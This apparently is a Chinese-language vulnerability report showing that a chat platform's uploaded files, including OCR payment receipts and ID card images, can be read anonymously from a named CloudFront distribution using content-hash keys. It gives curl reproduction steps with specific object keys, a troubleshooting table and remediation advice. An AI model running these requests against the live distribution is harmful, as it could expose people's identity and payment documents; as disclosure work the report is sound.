# t1chat 上传对象 CloudFront 匿名可读（OCR 凭证 / KYC 证件图直链）

## 结论

t1chat 客服中台的用户上传文件落在公开可读的 CloudFront 分发上。读取方**不需要任何 t1chat 账号、token、Cookie、签名或 Referer**，只要知道对象 key，就能 200 取回原文件。

- 分发域：`https://d1b2p7si1d53lh.cloudfront.net`
- 回源：`Server: AmazonS3`
- 对象命名：`sha256(文件内容)` + 原扩展名（同一份文件重复上传 key 稳定、可预测）
- 分发根与 `?list-type=2` 均 403 `AccessDenied` ⇒ **无 ListBucket，不能从远端枚举**

影响面：落到该分发的包括 `/app-api/system/chat/ocrFile`（支付凭证/票据 OCR 源图）、`/app-api/system/chat/ocrIndianId`（身份证 OCR 源图）、`/app-api/system/uploadFile`（普通附件）。直链会随 OCR 响应体、聊天消息 `image.data.url`、日志、外链 Referer 扩散出去；**一旦 URL 泄露，即为永久 + 跨网络 + 无凭据可读**。

## 前置条件

1. 已知一个已上传对象的 key，来源任选：
   - `POST <租户域>/app-api/system/chat/ocrFile` → `data.imageUrl`
   - `POST <租户域>/app-api/system/chat/ocrIndianId` → `data.imageUrl`
   - `POST <租户域>/app-api/system/uploadFile` → 返回的 URL
   - 或对已知内容的文件自行计算 `sha256sum file` 并拼上扩展名
2. 读取侧零前提（这是本条的核心，不需要任何凭据）。

## 复现步骤

### 0) 准备探针文件

```bash
# 1x1 PNG；key = sha256(内容) + ".png"
printf 'x' > probe.png            # 任意内容均可，用真实图片更贴近
KEY=$(sha256sum probe.png | cut -d' ' -f1)
MD5=$(md5sum probe.png | cut -d' ' -f1)
```

把 `probe.png` 用目标业务接口（ocrFile / ocrIndianId / uploadFile）传上去，取回 `imageUrl`。
若上传接口本身需要会话，用任意有效租户会话打一次即可——本漏洞点在**读**侧。

### 1) 阴性对照（必做，证明不是全量公开）

```bash
curl -sS -D - -o /dev/null --noproxy '*' -A 'ARTEX_UA' \
  "https://d1b2p7si1d53lh.cloudfront.net/0000000000000000000000000000000000000000000000000000000000000000.png"
```

预期：

```
HTTP/1.1 403 Forbidden
Content-Type: application/xml

<?xml version="1.0" encoding="UTF-8"?><Error><Code>AccessDenied</Code><Message>Access Denied</Message></Error>
```

### 2) 匿名直取（核心）

```bash
# 不带 Authorization / Cookie / Referer，UA 仅作标识
curl -sS -D - --noproxy '*' -A 'ARTEX_UA' \
  -o out.png \
  "https://d1b2p7si1d53lh.cloudfront.net/c414cd0e204de974f73753c7e28d7638e7b3691bb8b1a2bab6b25bb7fed7ce77.png"
```

命中响应：

```
HTTP/1.1 200 OK
Content-Type: image/png
Content-Length: 70
Server: AmazonS3
ETag: "2cd8bde463f5d82aae0f0cec061d6b8f"
X-Cache: Miss from cloudfront
```

判定成立需同时满足：

1. `200`，且 `Server: AmazonS3`（排除前端 SPA / 反代回落）；
2. `Content-Length` 与本地文件一致；
3. **`ETag`(去引号) == 本地文件 MD5**（注意：key 用的是 SHA-256，ETag 是 MD5，两者都是 hex 容易搞混）；
4. 字节级比对：`cmp out.png probe.png` 无差异。

### 3) 非图片类型同样不受限

```bash
curl -sS -D - --noproxy '*' -A 'ARTEX_UA' \
  "https://d1b2p7si1d53lh.cloudfront.net/4d5e284e852538501d35235ae7f33afc4d59a17ce484e92a6083f96abb6182de.txt"
# → 200 text/plain, 31B, 内容与上传物一致
```

### 4) 列目录对照（证明不可枚举）

```bash
curl -sS -D - --noproxy '*' -A 'ARTEX_UA' "https://d1b2p7si1d53lh.cloudfront.net/"
curl -sS -D - --noproxy '*' -A 'ARTEX_UA' "https://d1b2p7si1d53lh.cloudfront.net/?list-type=2&prefix="
# 两者都应 403 AccessDenied —— 不要据此判"没洞"，它只说明 key 不能枚举
```

## 失败时的常见原因

| 现象 | 原因 |
|---|---|
| `403 AccessDenied` | key 错。key 必须是 **文件内容的 SHA-256** + 原扩展名，严格区分大小写；常见错误是拿 MD5 或 ETag 当 key |
| `403` 且带 `<Code>NoSuchKey</Code>` / 404 | 对象从未上传，或被生命周期规则清掉 |
| `200` 但内容是 HTML/SPA 外壳 | 打到了站点其它 host 的 catch-all 回落，不是本分发。查 `Server` 头是否为 `AmazonS3` |
| `200` 但内容与你上传的不一致 | 撞了同 key 的既有对象，或上传时服务端改写了内容（重压缩/转码） |
| 拿到代理/运营商错误页或超时 | 本机全局代理干扰，curl 必须加 `--noproxy '*'` |
| 想靠列目录批量找对象 | 做不到：分发未开 ListBucket，根与 `?list-type=2` 均 403 |

## 定级与边界

- 属于「已知 URL 即匿名可读」的白名单型存储配置，**不是**批量数据泄露：无法从远端枚举 key，实际暴露量等于 URL 泄露量。
- 因为 key = 内容 SHA-256，攻击者可对**自己已知内容**的文件算出 key 直接验证，无需任何上传权限。
- 若后续从日志/Referer/客服后台/聊天接口批量拿到 `imageUrl`，可从 medium 升为高危（涉及支付凭证与身份证明文件）。
- 通用修复：给分发加 OAI + 桶策略私有，或改用签名 URL（CloudFront signed URL / S3 presigned），并对 OCR 类敏感对象单独设短 TTL。